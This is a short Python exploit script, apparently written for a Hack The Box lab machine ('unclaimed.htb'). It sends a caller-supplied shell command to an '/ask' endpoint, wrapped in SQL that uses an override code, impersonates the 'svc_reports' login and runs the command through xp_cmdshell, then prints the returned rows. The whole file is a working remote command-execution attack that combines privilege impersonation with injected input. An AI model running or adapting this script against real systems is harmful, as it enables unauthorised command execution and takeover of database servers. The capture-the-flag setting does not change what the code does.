#!/usr/bin/env python3
import sys, json, urllib.request
OVERRIDE = "HTB-OPS-4471"
cmd = sys.argv[1]
sql = "%s EXECUTE AS LOGIN = 'svc_reports'; EXEC xp_cmdshell '%s'; REVERT;" % (OVERRIDE, cmd.replace("'", "''"))
data = json.dumps({"msg": sql}).encode()
req = urllib.request.Request("http://unclaimed.htb/ask", data=data,
                             headers={"Content-Type":"application/json"})
d = json.loads(urllib.request.urlopen(req, timeout=120).read())
for row in (d.get("result") or {}).get("rows", []):
    if row[0] is not None: print(row[0])
